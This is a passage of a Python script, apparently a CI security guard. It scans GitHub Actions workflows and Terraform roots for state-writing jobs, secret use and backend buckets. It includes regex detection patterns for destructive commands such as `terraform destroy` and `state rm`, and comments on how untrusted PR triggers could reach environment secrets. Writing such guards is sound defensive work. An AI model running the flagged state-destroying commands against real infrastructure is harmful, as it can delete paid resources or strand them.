            for k, v in doc.items():
                if isinstance(k, str) and k.lower() == "on":
                    on = v
                    break
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return {str(x) for x in on}
    if isinstance(on, dict):
        return {str(k) for k in on}
    return set()

jobs = []
for rel, (doc, text) in sorted(docs.items()):
    wenv = {k: str(v) for k, v in (doc.get("env") or {}).items()}
    for jn, body in (doc.get("jobs") or {}).items():
        if not isinstance(body, dict):
            continue
        j = Job()
        j.rel, j.name, j.body, j.wtext = rel, jn, body, text
        j.id = "%s::%s" % (rel, jn)
        j.env = dict(wenv); j.env.update({k: str(v) for k, v in (body.get("env") or {}).items()})
        j.has_env_key = "environment" in body
        j.env_raw = body.get("environment")
        j.arms = env_arms(j.env_raw)
        j.steps = [s for s in (body.get("steps") or []) if isinstance(s, dict)]
        j.dump = jdump(body)
        j.triggers = sorted(wf_triggers(doc))
        jobs.append(j)

def resolve(j, s):
    return ENV_EXPR.sub(lambda m: j.env.get(m.group(1), "\x00UNRESOLVED:%s\x00" % m.group(1)), str(s or ""))

def step_wd(j, s):
    wd = s.get("working-directory") or ((j.body.get("defaults") or {}).get("run") or {}).get("working-directory") or ""
    return resolve(j, wd).strip().rstrip("/")

APPLY = re.compile(r"(?<![-\w])terraform\s+apply(?![-\w])")
def apply_steps(j):
    for s in j.steps:
        if APPLY.search(str(s.get("run") or "")):
            yield s

# A STATE WRITE is `apply` OR `destroy`. The Tier-B classifier and G1h used `apply_steps` alone, so
# a job whose only Terraform verb was `terraform destroy` against a `soleur-terraform-state` root
# was Tier A: git-data-rung2-rehearsal.yml::teardown shipped with no `environment:` and the legacy
# loader only, and once O10 evicts HCLOUD_TOKEN/DOPPLER_TOKEN_TF from prd_terraform its destroy
# would run credential-less and strand a paid host. A destroy needs the same credentials as the
# apply and writes the same state object. G4b and G5 keep `apply_steps`: they reason about -target
# lists and plan_only guards, which a teardown carries neither of.
# #6604 step 7 widened it to `state rm|mv|push`: the single-use workspaces-plaintext-forget.yml (retired in
# #6604 PR B) wrote this state with `terraform state rm` and no apply at all, which must classify exactly
# like an apply (G1h). The widening stays for any future state-write-only job.
STATE_WRITE = re.compile(r"(?<![-\w])terraform\s+(apply|destroy|state\s+(rm|mv|push))(?![-\w])")
def state_write_steps(j):
    for s in j.steps:
        if STATE_WRITE.search(str(s.get("run") or "")):
            yield s

# ── 3. Terraform model ─────────────────────────────────────────────────────────────
def tf_files(root):
    res = []
    d = os.path.join(REPO, root)
    if os.path.isdir(d):
        for f in sorted(os.listdir(d)):
            if f.endswith(".tf") and not f.startswith("."):  # Terraform ignores dotfiles
                res.append(os.path.join(d, f))
    return res

def tf_roots():
    """Every directory under apps/*/infra or infra/ that holds at least one .tf file."""
    roots = set()
    for base in [os.path.join(REPO, "infra")] + \
                [os.path.join(REPO, "apps", a, "infra") for a in
                 (sorted(os.listdir(os.path.join(REPO, "apps"))) if os.path.isdir(os.path.join(REPO, "apps")) else [])]:
        if not os.path.isdir(base):
            continue
        for dp, _dn, fn in os.walk(base):
            if any(f.endswith(".tf") for f in fn):
                roots.add(os.path.relpath(dp, REPO))
    return sorted(roots)

def block_bodies(text, opener, src=None):
    """Brace-counted bodies of every block whose opening line matches `opener` (a compiled regex
    anchored at line start, optional indentation allowed for the removed/moved openers). Returns (match, body).
    `src`, when given, is a same-length original of `text`: braces are counted on `text` (a scrubbed copy) and
    the body is sliced from `src`, so a brace inside a string or heredoc cannot move a block's end."""
    res = []
    for m in opener.finditer(text):
        i = text.index("{", m.end() - 1) if "{" not in m.group(0) else m.start() + m.group(0).index("{")
        depth, k = 0, i
        while k < len(text):
            if text[k] == "{":
                depth += 1
            elif text[k] == "}":
                depth -= 1
                if depth == 0:
                    break
            k += 1
        res.append((m, (text if src is None else src)[i + 1:k]))
    return res

RES_OPEN = re.compile(r'^resource\s+"([A-Za-z0-9_]+)"\s+"([A-Za-z0-9_]+)"\s*\{', re.M)
# `removed`/`moved` may be INDENTED (HCL ignores indentation), so the openers allow leading blanks; the scan runs on
# hcl_code_only(text) so a `removed {` inside a comment or a heredoc body is not a block.
REMOVED_OPEN = re.compile(r'^[ \t]*removed\s*\{', re.M)
MOVED_OPEN = re.compile(r'^[ \t]*moved\s*\{', re.M)
_HCL_HEREDOC = re.compile(r"<<-?[ \t]*([A-Za-z_][A-Za-z0-9_]*)[ \t]*\r?$", re.M)
def hcl_code_only(text):
    """`text` with every `#` / `//` comment, `/* */` comment and heredoc body overwritten by spaces (newlines kept, so
    offsets and line starts are unchanged). Quoted strings are tracked (a `//` inside "https://x" is not a comment);
    HCL strings never span lines, so a newline closes one. FAIL-OPEN direction, stated plainly: an unterminated
    heredoc or block comment blanks to end of file, and hiding a `removed`/`moved` block turns G4h green. Two things
    bound that: terraform rejects an unterminated heredoc or comment, so such a file cannot reach apply; and G4h4 pins
    the LIVE removed/moved counts to the unscrubbed count, so a real block blanked on a real file reds it. The G4h
    probe strings below only cover the shapes written into them, not an arbitrary real file."""
    out, i, n, in_str = [], 0, len(text), False
    blank = lambda seg: re.sub(r"[^\n]", " ", seg)
    while i < n:
        c = text[i]
        if in_str:
            if c == "\\" and i + 1 < n:
                out.append(text[i:i + 2]); i += 2; continue
            if c in '"\n':
                in_str = False
            out.append(c); i += 1; continue
        if c == '"':
            in_str = True; out.append(c); i += 1; continue
        if c == "#" or text.startswith("//", i):
            j = text.find("\n", i); j = n if j < 0 else j
            out.append(blank(text[i:j])); i = j; continue
        if text.startswith("/*", i):
            j = text.find("*/", i + 2); j = n if j < 0 else j + 2
            out.append(blank(text[i:j])); i = j; continue
        hm = _HCL_HEREDOC.match(text, i) if text.startswith("<<", i) else None
        if hm:
            em = re.compile(r"^[ \t]*" + re.escape(hm.group(1)) + r"[ \t]*\r?$", re.M).search(text, hm.end())
            k = em.end() if em else n
            out.append(text[i:hm.end()]); out.append(blank(text[hm.end():k])); i = k; continue
        out.append(c); i += 1
    return "".join(out)
def read_tf(path):
    """The ONE reader of a `.tf` file for Guard 4: the file's text with comments and heredoc bodies blanked
    (hcl_code_only). Every Guard 4 reader (the removed/moved collectors, declared_addrs, base_declared) goes through
    it, so a resource wrapped in a comment is not "declared" and a `removed {` in a comment is not a block."""
    return hcl_code_only(open(path, encoding="utf-8", errors="replace").read())
def _g9_scrub_hcl(text):
    """Fail-closed HCL2 scrubber for G9a/G9b/G1h: tracks nested `${...}`/`%{...}` interpolations
    inside BOTH double-quoted strings AND top-level heredocs via stack frames (`("str",)`,
    `("heredoc", end_re)`, `["interp", brace_depth]`), blanks `#`/`//`/`/* */` comments, heredoc
    bodies, interpolation bodies, and braces inside strings (preserving offsets/newlines).
    Returns (unterminated, has_block_comment, has_heredoc, scrubbed)."""
    out, i, n = [], 0, len(text)
    stack = []
    unterm, has_bc, has_hd = False, False, False
    blank = lambda seg: re.sub(r"[^\n]", " ", seg)
    while i < n:
        ch = text[i]
        if stack and stack[-1][0] == "str":
            nested = len(stack) > 1
            if ch == "\\":
                if i + 1 >= n or text[i + 1] == "\n":
                    unterm = True; out.append(" "); i += 1; continue
                out.append("  " if nested else text[i:i + 2]); i += 2; continue
            if text.startswith("$${", i) or text.startswith("%%{", i):
                out.append("  " if nested else text[i:i + 2]); i += 2; continue
            if text.startswith("${", i) or text.startswith("%{", i):
                # Emit $\x01 / %\x01 (same 2-char width, zero braces, unerasable template sentinel for G9a).
                stack.append(["interp", 1]); out.append("  " if nested else (ch + "\x01")); i += 2; continue
            if ch == "\n":
                unterm = True; stack.pop(); out.append(ch); i += 1; continue
            if ch == '"':
                stack.pop(); out.append(" " if nested else ch); i += 1; continue
            out.append(" " if (nested or ch in "{}") else ch); i += 1; continue
        if stack and stack[-1][0] == "heredoc":
            if i == 0 or text[i - 1] == "\n":
                em = stack[-1][1].match(text, i)
                if em:
                    stack.pop(); out.append(" " * (em.end() - i)); i = em.end(); continue
            if text.startswith("$${", i) or text.startswith("%%{", i):
                out.append("  "); i += 2; continue
            if text.startswith("${", i) or text.startswith("%{", i):
                stack.append(["interp", 1]); out.append(ch + "\x01"); i += 2; continue
            out.append("\n" if ch == "\n" else " "); i += 1; continue
        if stack and stack[-1][0] == "interp":
            if ch == '"':
                stack.append(("str",)); out.append(" "); i += 1; continue
            if ch == "{":
                stack[-1][1] += 1; out.append(" "); i += 1; continue
            if ch == "}":
                stack[-1][1] -= 1
                if stack[-1][1] == 0:
                    stack.pop()
                out.append(" "); i += 1; continue
            if ch == "#" or text.startswith("//", i):
                j = text.find("\n", i); j = n if j < 0 else j
                out.append(" " * (j - i)); i = j; continue
            if text.startswith("/*", i):
                has_bc = True
                j = text.find("*/", i + 2)
                if j < 0:
                    unterm = True; out.append(blank(text[i:n])); i = n; continue
                j += 2; out.append(blank(text[i:j])); i = j; continue
            if text.startswith("<<", i):
                # Fail closed on heredoc inside ${...}/%{...} interpolation (prevents lexer desync).
                unterm = True; out.append("  "); i += 2; continue
            out.append("\n" if ch == "\n" else " "); i += 1; continue
        if ch == '"':
            stack.append(("str",)); out.append(ch); i += 1; continue
        if ch == "#" or text.startswith("//", i):
            j = text.find("\n", i); j = n if j < 0 else j
            out.append(" " * (j - i)); i = j; continue
        if text.startswith("/*", i):
            has_bc = True
            j = text.find("*/", i + 2)
            if j < 0:
                unterm = True; out.append(blank(text[i:n])); i = n; continue
            j += 2; out.append(blank(text[i:j])); i = j; continue
        if text.startswith("<<", i):
            has_hd = True
            hm = _G9_HEREDOC.match(text, i)
            if not hm:
                unterm = True; out.append(ch); i += 1; continue
            # HCL2 trims all horizontal Unicode whitespace on closing heredoc markers for BOTH << and <<-
            # (`hashicorp/hcl/v2/hclsyntax/scanner.go`: strings.TrimSpace on both forms).
            end_re = re.compile(r"[^\S\n]*" + re.escape(hm.group(2)) + r"[^\S\n]*(?=\n|$)")
            stack.append(("heredoc", end_re))
            out.append(text[i:hm.end()]); i = hm.end(); continue
        out.append(ch); i += 1
    if stack:
        unterm = True
    return unterm, has_bc, has_hd, "".join(out)

_G9_HEREDOC = re.compile(r"<<(-?)[ \t]*([A-Za-z_][A-Za-z0-9_-]*)[^\S\n]*\n")
_G9_UNICODE_ESC = re.compile(r"\\[uU][0-9A-Fa-f]{4}")
G9_BACKEND_OPEN = re.compile(r'(?<![A-Za-z0-9_])backend(?:[ \t\r\n]*"s3"|[ \t\r\n]+s3)[ \t\r\n]*\{', re.M)
G9_REMOTE_OPEN = re.compile(r'^[ \t]*data(?:[ \t\r\n]*"terraform_remote_state"|[ \t\r\n]+terraform_remote_state)' + r'(?:[ \t\r\n]*"([^"\n]+)"|[ \t\r\n]+([A-Za-z_\u0080-\uffff][A-Za-z0-9_\u0080-\uffff-]*))' + r'[ \t\r\n]*\{', re.M)
G9_CONFIG_ASSIGN = re.compile(r'^[ \t]*"?config"?[ \t]*=[ \t]*(.*)$')
G9_ALLOWED_PR_BACKENDS = {
    ("apps/web-platform/infra/sentry", "web-platform/sentry/terraform.tfstate"),
    ("infra/rundevoo-run", "rundevoo-run/terraform.tfstate"),
}
G9_ALLOWED_PR_ROOTS = {r for r, _k in G9_ALLOWED_PR_BACKENDS}
G9_ALLOWED_REMOTE_READERS = {("apps/web-platform/infra", "web-platform/sentry/terraform.tfstate")}
# ADR-241 D7: git-data-root-key uses a partial backend supplied with `-backend-config=bucket=soleur-terraform-state-privileged`
# at init time; every other `backend "s3"` root must declare a single static literal `bucket`.
G9A_PARTIAL_BACKEND_ALLOW = {"apps/web-platform/infra/git-data-root-key"}
G9_PRUNE_DIRS = {".git", "node_modules", ".next", ".soleur", ".worktrees", ".grok"}
_G9_STATIC_ENTRY = re.compile(r'^([A-Za-z_][A-Za-z0-9_-]*|"[^"\x01]*")[ \t]*[=:][ \t]*(.*)$', re.S)
_G9_STATIC_BLOCK = re.compile(r'^[A-Za-z_][A-Za-z0-9_-]*(?:[ \t]+(?:"[^"\x01]*"|[A-Za-z_][A-Za-z0-9_-]*))*[ \t]*\{[\s\S]*\}$')
_G9_LIT_STR = re.compile(r'^"([^"\x01]*)"$')

def _g9_parse_hcl_obj_entries(body, allow_blocks=False):
    """Character-level depth-0 HCL2 object/block entry parser over `_g9_scrub_hcl`-scrubbed text.
    Splits top-level entries on newline or comma while tracking `{}`/`[]`/`()` and `"..."` strings,
    and requires every non-empty entry to have a static uninterpolated key (refusing `(expr) = ...`,
    `"${...}" = ...`, `{ for ... }`, and same-line closing-brace bypasses). Returns (ok, [(key, rhs)])."""
    entries, buf = [], []
    depth, in_str, i, n = 0, False, 0, len(body)
    def _flush():
        seg = "".join(buf).strip()
        buf.clear()
        if not seg:
            return True
        if allow_blocks and _G9_STATIC_BLOCK.match(seg):
            return True
        m = _G9_STATIC_ENTRY.match(seg)
        if not m:
            return False
        entries.append((m.group(1).strip('"'), m.group(2).strip()))
        return True
    while i < n:
        ch = body[i]
        if in_str:
            if ch == "\\" and i + 1 < n:
                buf.append(body[i:i + 2]); i += 2; continue
            if ch == '"':
                in_str = False
            buf.append(ch); i += 1; continue
        if ch == '"':
            in_str = True; buf.append(ch); i += 1; continue
        if ch in "{[(":
            depth += 1; buf.append(ch); i += 1; continue
        if ch in "}])":
            depth -= 1
            if depth < 0:
                return False, entries
            buf.append(ch); i += 1; continue
        if depth == 0 and ch in "\n,":
            if not _flush():
                return False, entries
            i += 1; continue
        buf.append(ch); i += 1
    if in_str or depth != 0 or not _flush():
        return False, entries
    return True, entries
def _g9_as_list(val):
    return val if isinstance(val, list) else ([val] if val is not None else [])

def _iter_yaml_scalars(node):
    """Yield every raw unescaped string key and scalar value from parsed YAML (immune to JSON/YAML escapes)."""
    if isinstance(node, str):
        yield node
    elif isinstance(node, dict):
        for k, v in node.items():
            if isinstance(k, str):
                yield k
            yield from _iter_yaml_scalars(v)
    elif isinstance(node, list):
        for item in node:
            yield from _iter_yaml_scalars(item)

BACKEND_OPEN = re.compile(r'^\s*backend\s+"s3"\s*\{', re.M)

tf_root_files = {r: tf_files(r) for r in tf_roots()}
n_tf = sum(len(v) for v in tf_root_files.values())
print("IPT_TF_SCANNED=%d" % n_tf, file=sys.stderr)

# environment name map + main policies (env_body_of keeps each env resource's body so
# G1d-bis can inspect its deployment_branch_policy block)
env_name_of, env_body_of, main_policy_envs = {}, {}, set()
policy_bodies = []
for r, fl in tf_root_files.items():
    for p in fl:
        t = open(p, encoding="utf-8", errors="replace").read()
        for m, b in block_bodies(t, RES_OPEN):
            typ, nm = m.group(1), m.group(2)
            if typ == "github_repository_environment":
                lit = re.search(r'^\s*environment\s*=\s*"([^"]+)"', b, re.M)
                if lit:
                    env_name_of[nm] = lit.group(1)
                    env_body_of[lit.group(1)] = b
            elif typ == "github_repository_environment_deployment_policy":
                policy_bodies.append(b)
for b in policy_bodies:
    if not re.search(r'^\s*branch_pattern\s*=\s*"main"\s*$', b, re.M):
        continue
    lit = re.search(r'^\s*environment\s*=\s*"([^"]+)"', b, re.M)
    if lit:
        main_policy_envs.add(lit.group(1)); continue
    ref = re.search(r'^\s*environment\s*=\s*github_repository_environment\.([A-Za-z0-9_]+)\.environment', b, re.M)
    if ref and ref.group(1) in env_name_of:
        main_policy_envs.add(env_name_of[ref.group(1)])

# backend bucket(s) per root — repo-wide walk over BOTH `.tf` (scrubbed) and `.tf.json` accumulated
# Single unified repo-wide `.tf`/`.tf.json`/`.tofu*`/`.tfbackend` walk feeding BOTH `root_buckets` (G1h + Tier-B)
# and Guard 9 (`g9a_pr_backends`, `g9a_remote_readers`, `g9a_errs`, `g9_scrub_cache`, `g9a_files_seen`).
root_buckets = {}
g9a_pr_backends, g9a_remote_readers, g9a_errs = set(), set(), []
g9_scrub_cache = {}
g9a_files_seen = 0
g9a_visited_files = set()

# Check primary infra bases for symlinks BEFORE os.path.isdir (dangling symlink safety).
for _b in [os.path.join(REPO, "infra")] + [
    os.path.join(REPO, "apps", a, "infra")
    for a in (sorted(os.listdir(os.path.join(REPO, "apps"))) if os.path.isdir(os.path.join(REPO, "apps")) else [])
]:
    if os.path.islink(_b):
        g9a_errs.append("symlink-base:%s" % os.path.relpath(_b, REPO).replace(os.sep, "/"))

for _dp, _dn, _fn in os.walk(REPO, followlinks=False):
    rel_dp = os.path.relpath(_dp, REPO).replace(os.sep, "/")
    in_infra = (rel_dp == "infra" or rel_dp.startswith("infra/")
                or bool(re.match(r"^apps/[^/]+/infra(?:/|$)", rel_dp)))
    keep_dn = []
    for d in sorted(_dn):
        if d in G9_PRUNE_DIRS:
            continue
        full_d = os.path.join(_dp, d)
        rel_d = os.path.relpath(full_d, REPO).replace(os.sep, "/")
        if d == ".terraform" and os.path.isdir(full_d) and not os.path.islink(full_d):
            continue
        if os.path.islink(full_d):
            if in_infra or rel_d == "infra" or bool(re.match(r"^apps/[^/]+/infra$", rel_d)):
                g9a_errs.append("symlink:%s" % rel_d)
            continue
        keep_dn.append(d)
    _dn[:] = keep_dn
    root_rel = "." if rel_dp == "." else rel_dp
    bset = set()
    for _f in sorted(_fn):
        if _f.startswith("."):
            continue
        if _f.endswith(".tofu") or _f.endswith(".tofu.json"):
            rel_fp = os.path.relpath(os.path.join(_dp, _f), REPO).replace(os.sep, "/")
            g9a_errs.append("forbidden-tofu:%s" % rel_fp)
            continue
        if _f.endswith(".tfbackend"):
            _fp_tb = os.path.join(_dp, _f)
            if not os.path.islink(_fp_tb):
                _raw_tb = open(_fp_tb, encoding="utf-8", errors="replace").read()
                if PR_READABLE_STATE_BUCKET in _raw_tb:
                    g9a_errs.append("tfbackend-pr-readable:%s" % os.path.relpath(_fp_tb, REPO).replace(os.sep, "/"))
            continue
        if not (_f.endswith(".tf") or _f.endswith(".tf.json")):
            continue
        _fp = os.path.join(_dp, _f)
        rel_fp = os.path.relpath(_fp, REPO).replace(os.sep, "/")
        if os.path.islink(_fp):
            g9a_errs.append("symlink:%s" % rel_fp)
            continue
        g9a_files_seen += 1
        g9a_visited_files.add(rel_fp)
        raw_t = open(_fp, encoding="utf-8", errors="replace").read()
        has_bom = raw_t.startswith("\ufeff")
        if has_bom:
            g9a_errs.append("bom:%s" % rel_fp)
            raw_t = raw_t.lstrip("\ufeff")
        has_uesc = bool(_G9_UNICODE_ESC.search(raw_t))
        if has_uesc:
            g9a_errs.append("unicode-escape:%s" % rel_fp)
        if _f.endswith(".tf.json"):
            try:
                jdoc = json.loads(raw_t)
            except Exception as exc:
                g9a_errs.append("bad-json:%s:%s" % (rel_fp, type(exc).__name__))
                continue
            if not isinstance(jdoc, dict):
                g9a_errs.append("bad-json:%s:non-dict" % rel_fp)
                continue
            for tf_blk in _g9_as_list(jdoc.get("terraform")):
                if not isinstance(tf_blk, dict):
                    continue
                for be_blk in _g9_as_list(tf_blk.get("backend")):
                    if not isinstance(be_blk, dict):
                        continue
                    for s3_blk in _g9_as_list(be_blk.get("s3")):
                        if not isinstance(s3_blk, dict):
                            g9a_errs.append("non-literal-backend-bucket:%s" % rel_fp)
                            continue
                        bval = s3_blk.get("bucket")
                        if not isinstance(bval, str) or not bval or "${" in bval or "%{" in bval:
                            g9a_errs.append("non-literal-backend-bucket:%s" % rel_fp)
                            continue
                        bset.add(bval)
                        if bval == PR_READABLE_STATE_BUCKET:
                            g9a_pr_backends.add((root_rel, str(s3_blk.get("key") or "")))
            for d_blk in _g9_as_list(jdoc.get("data")):
                if not isinstance(d_blk, dict):
                    continue
                for rs_blk in _g9_as_list(d_blk.get("terraform_remote_state")):
                    if not isinstance(rs_blk, dict):
                        continue
                    for _nm, cfgs in rs_blk.items():
                        for cfg_wrap in _g9_as_list(cfgs):
                            if not isinstance(cfg_wrap, dict):
                                continue
                            cfg_val = cfg_wrap.get("config")
                            if cfg_val is not None and not isinstance(cfg_val, (dict, list)):
                                g9a_errs.append("non-literal-remote-config:%s" % rel_fp)
                                continue
                            for c_blk in _g9_as_list(cfg_val):
                                if not isinstance(c_blk, dict):
                                    g9a_errs.append("non-literal-remote-config:%s" % rel_fp)
                                    continue
                                bval = c_blk.get("bucket")
                                if bval == PR_READABLE_STATE_BUCKET:
                                    g9a_remote_readers.add((root_rel, str(c_blk.get("key") or "")))
                                elif not isinstance(bval, str) or not bval or "${" in bval or "%{" in bval or PR_READABLE_STATE_BUCKET in bval:
                                    g9a_errs.append("non-literal-remote-bucket:%s" % rel_fp)
            continue
        unterm, has_bc, has_hd, sc_t = _g9_scrub_hcl(raw_t)
        if root_rel in G9_ALLOWED_PR_ROOTS:
            g9_scrub_cache[rel_fp] = (unterm, has_bc, has_hd, has_bom, has_uesc, sc_t)
        if unterm:
            g9a_errs.append("unterminated-hcl:%s" % rel_fp)
        for _m, b in block_bodies(sc_t, G9_BACKEND_OPEN):
            be_ok, be_entries = _g9_parse_hcl_obj_entries(b, allow_blocks=True)
            lit_buckets, lit_keys, be_bad = [], [], not be_ok
            for _ek, _erhs in be_entries:
                if _ek == "bucket":
                    _lm = _G9_LIT_STR.match(_erhs)
                    if _lm and _lm.group(1):
                        lit_buckets.append(_lm.group(1))
                    else:
                        be_bad = True
                elif _ek == "key":
                    _km = _G9_LIT_STR.match(_erhs)
                    if _km:
                        lit_keys.append(_km.group(1))
            bset.update(lit_buckets)
            key_val = lit_keys[0] if len(lit_keys) == 1 else ""
            if PR_READABLE_STATE_BUCKET in lit_buckets or PR_READABLE_STATE_BUCKET in b:
                g9a_pr_backends.add((root_rel, key_val))
            if be_bad or (len(lit_buckets) != 1 and not (len(lit_buckets) == 0 and root_rel in G9A_PARTIAL_BACKEND_ALLOW)):
                g9a_errs.append("non-literal-backend-bucket:%s" % rel_fp)
        for _m, b in block_bodies(sc_t, G9_REMOTE_OPEN):
            # Extract ONLY depth-0 literal `config = { ... }` inside `data "terraform_remote_state"`, refusing
            # nested `defaults.config` decoys, trailing selectors (`{ a = ... }.a`), `{ for ... }` comprehensions,
            # computed/templated keys (`(local.k) = ...`, `"${...}" = ...`), same-line closing-brace bypasses,
            # and any config map without a single depth-0 literal `bucket` attribute.
            cfg_bodies, cfg_nonlit = [], False
            _bd, _pos = 0, 0
            for _ln in b.splitlines(True):
                if _bd == 0:
                    _cm = G9_CONFIG_ASSIGN.match(_ln.rstrip("\r\n"))
                    if _cm:
                        _rhs_c = _cm.group(1).strip()
                        if not _rhs_c.startswith("{"):
                            cfg_nonlit = True
                        else:
                            _bi = _pos + _ln.index("{")
                            _cd, _ck = 0, _bi
                            while _ck < len(b):
                                if b[_ck] == "{":
                                    _cd += 1
                                elif b[_ck] == "}":
                                    _cd -= 1
                                    if _cd == 0:
                                        break
                                _ck += 1
                            if _cd != 0:
                                cfg_nonlit = True
                            else:
                                _eol = b.find("\n", _ck + 1)
                                _tail = b[_ck + 1:(_eol if _eol >= 0 else len(b))].strip()
                                _cb = b[_bi + 1:_ck]
                                if _tail or re.match(r"^\s*for\b", _cb):
                                    cfg_nonlit = True
                                else:
                                    cfg_bodies.append(_cb)
                _bd += _ln.count("{") - _ln.count("}")
                if _bd < 0:
                    _bd = 0
                _pos += len(_ln)
            if cfg_nonlit or len(cfg_bodies) != 1:
                g9a_errs.append("non-literal-remote-config:%s" % rel_fp)
                continue
            for cb in cfg_bodies:
                cb_ok, cb_entries = _g9_parse_hcl_obj_entries(cb, allow_blocks=False)
                if not cb_ok:
                    g9a_errs.append("non-literal-remote-config:%s" % rel_fp)
                    continue
                lit_buckets, lit_keys, cb_bad_bucket, cb_bad_key = [], [], False, False
                for _ek, _erhs in cb_entries:
                    if _ek == "bucket":
                        _lm = _G9_LIT_STR.match(_erhs)
                        if _lm and _lm.group(1):
                            lit_buckets.append(_lm.group(1))
                        else:
                            cb_bad_bucket = True
                    elif _ek == "key":
                        _km = _G9_LIT_STR.match(_erhs)
                        if _km and _km.group(1):
                            lit_keys.append(_km.group(1))
                        else:
                            cb_bad_key = True
                key_val = lit_keys[0] if len(lit_keys) == 1 else ""
                if PR_READABLE_STATE_BUCKET in lit_buckets or PR_READABLE_STATE_BUCKET in cb:
                    g9a_remote_readers.add((root_rel, key_val))
                if cb_bad_bucket or len(lit_buckets) != 1:
                    g9a_errs.append("non-literal-remote-bucket:%s" % rel_fp)
                if cb_bad_key:
                    g9a_errs.append("non-literal-remote-config:%s" % rel_fp)
    if bset:
        root_buckets[root_rel] = bset
root_bucket = {r: sorted(bs)[0] for r, bs in root_buckets.items()}
state_roots = {r for r, bs in root_buckets.items() if bs & STATE_WRITE_BUCKETS}

# Shared G1h / Tier-B state-write helpers (defined once so Tier-B classification and G1h share one mechanism).
G1H_STATE_WRITE = re.compile(
    r"""(?<![-\w])terraform\s+(?:-chdir=(?:"[^"]+"|'[^']+'|\S+)\s+)?(apply|destroy|import|taint|untaint|refresh|"""
    r"""state\s+(rm|mv|push|replace-provider)|workspace\s+(new|delete))(?![-\w])"""
)
G1H_CHDIR_RE = re.compile(r"""(?<![-\w])terraform\s+-chdir=(?:"([^"]+)"|'([^']+)'|([^\s'"`;&|)}]+))""")
G1H_CD_RE = re.compile(r"""(?:^|[;&|({]\s*|\n\s*|\b(?:then|do)\s+)(?:cd|pushd)\s+(?:--\s+)?(?:"([^"]+)"|'([^']+)'|([^\s'"`;&|)}]+))""")
G1H_ENV_C_RE = re.compile(r"""(?<![-\w])env\s+(?:-[^\s]+\s+)*-C\s*(?:"([^"]+)"|'([^']+)'|([^\s'"`;&|)}]+))""")
def _g1h_norm(p):
    p = p.strip()
    if not p:
        return ""
    n = posixpath.normpath(p)
    return "" if n == "." else n

def _ci_get_dict(d, key):
    if not isinstance(d, dict):
        return None
    kl = key.lower()
    for k, v in d.items():
        if isinstance(k, str) and k.lower() == kl:
            return v
    return None

def _g1h_job_steps(j):
    st = list(j.steps)
    for k, v in j.body.items():
        if isinstance(k, str) and k != "steps" and k.lower() == "steps" and isinstance(v, list):
            st.extend(s for s in v if isinstance(s, dict))
    return st

def _g1h_step_wds(j, s):
    base_wds = set()
    w = _g1h_norm(step_wd(j, s))
    if w:
        base_wds.add(w)
    for src_d in (s, _ci_get_dict(_ci_get_dict(j.body, "defaults"), "run"), _ci_get_dict(_ci_get_dict(docs.get(j.rel, ({}, ""))[0] or {}, "defaults"), "run")):
        wv = _ci_get_dict(src_d, "working-directory")
        if wv:
            wn = _g1h_norm(resolve(j, wv))
            if wn:
                base_wds.add(wn)
    wds = set(base_wds)
    run_t = str(_ci_get_dict(s, "run") or "")
    for m in G1H_CHDIR_RE.finditer(run_t):
        raw_d = resolve(j, m.group(1) or m.group(2) or m.group(3))
        wn = _g1h_norm(raw_d)
        if wn:
            wds.add(wn)
        for bw in list(base_wds):
            jw = _g1h_norm(posixpath.join(bw, raw_d))
            if jw:
                wds.add(jw)
    cur_wds = set(base_wds) or {""}
    dir_hits = sorted(
        [(m.start(), resolve(j, m.group(1) or m.group(2) or m.group(3))) for m in G1H_CD_RE.finditer(run_t)]
        + [(m.start(), resolve(j, m.group(1) or m.group(2) or m.group(3))) for m in G1H_ENV_C_RE.finditer(run_t)],
        key=lambda x: x[0],
    )
    for _pos_d, raw_d in dir_hits:
        next_cur = set()
        wn = _g1h_norm(raw_d)
        if wn:
            wds.add(wn)
            next_cur.add(wn)
        for cw in cur_wds:
            jw = _g1h_norm(posixpath.join(cw, raw_d) if cw else raw_d)
            if jw:
                wds.add(jw)
                next_cur.add(jw)
        if next_cur:
            cur_wds = next_cur
    return wds

# Local actions referenced via `uses: ./<dir>` outside `.github/actions/` and `.github/workflows/` (shared by G1h & G9c).
_local_action_dirs = set()
_repo_norm = os.path.normpath(REPO)
for _rel_la, (_doc_la, _raw_la) in sorted(docs.items()):
    for sc in _iter_yaml_scalars(_doc_la):
        if sc.startswith("./"):
            n_rel = posixpath.normpath(sc)
            if n_rel == ".github/actions" or n_rel.startswith(".github/actions/") or n_rel == ".github/workflows" or n_rel.startswith(".github/workflows/"):
                continue
            cand = os.path.normpath(os.path.join(REPO, n_rel))
            if (cand == _repo_norm or cand.startswith(_repo_norm + os.sep)) and os.path.isdir(cand):
                if os.path.isfile(os.path.join(cand, "action.yml")) or os.path.isfile(os.path.join(cand, "action.yaml")):
                    _local_action_dirs.add(cand)

# ── 4. Tier-B classification ───────────────────────────────────────────────────────
for j in jobs:
    j.names_env_secret = bool(SEC_REF.search(j.dump))
    j.applies_state_root = any(
        bool(_g1h_step_wds(j, s) & state_roots)
        for s in _g1h_job_steps(j)
        if G1H_STATE_WRITE.search(str(_ci_get_dict(s, "run") or ""))
    )
    j.tier_b = j.names_env_secret or j.applies_state_root
tierb = [j for j in jobs if j.tier_b]
print("IPT_TIERB=%s" % " ".join(sorted(j.id for j in tierb)), file=sys.stderr)

# ── Guard 1 ────────────────────────────────────────────────────────────────────────
# A local reusable-workflow CALLER (`uses: ./.github/workflows/<f>.yml`) cannot carry `environment:`
# (GitHub rejects the key on a calling job), yet it MUST pass an environment secret by name: one the
# caller does not pass resolves to "" in the called workflow, with no error (GitHub docs, "Reuse
# workflows" -> using environment secrets; #12873 dropped it to satisfy this row, so the bastion
# route read an empty token and HELD). Such a caller is covered when the called file is a
# `workflow_call` workflow in this census and at least one of its jobs is Tier B, and every Tier-B
# job there declares an `environment:` whose arms are all Tier-B environments: that environment
# gates the run and supplies the secret's value. A remote `uses:` (`owner/repo/...@ref`) is never
# covered, because its jobs are not in this census. Two more limits (#13054 security review, 3 rounds):
#   * the caller's triggers must ALL be in an ALLOWLIST of events a third party cannot start with
#     their own code in reach. The called job runs with the CALLER's `github` context, and G1f reads
#     only the called job's own trigger (`workflow_call`), so it never sees a head checkout. Events
#     that run on the DEFAULT-BRANCH ref while carrying PR or fork data (`pull_request_target`,
#     `workflow_run`, `issue_comment`, `check_suite`, `issues`, ...) are admitted by the main-only
#     policy. A caller that is itself `workflow_call` runs in its TOP caller's context, which this
#     row cannot see from the middle, so nested chains fail closed. A denylist missed the events
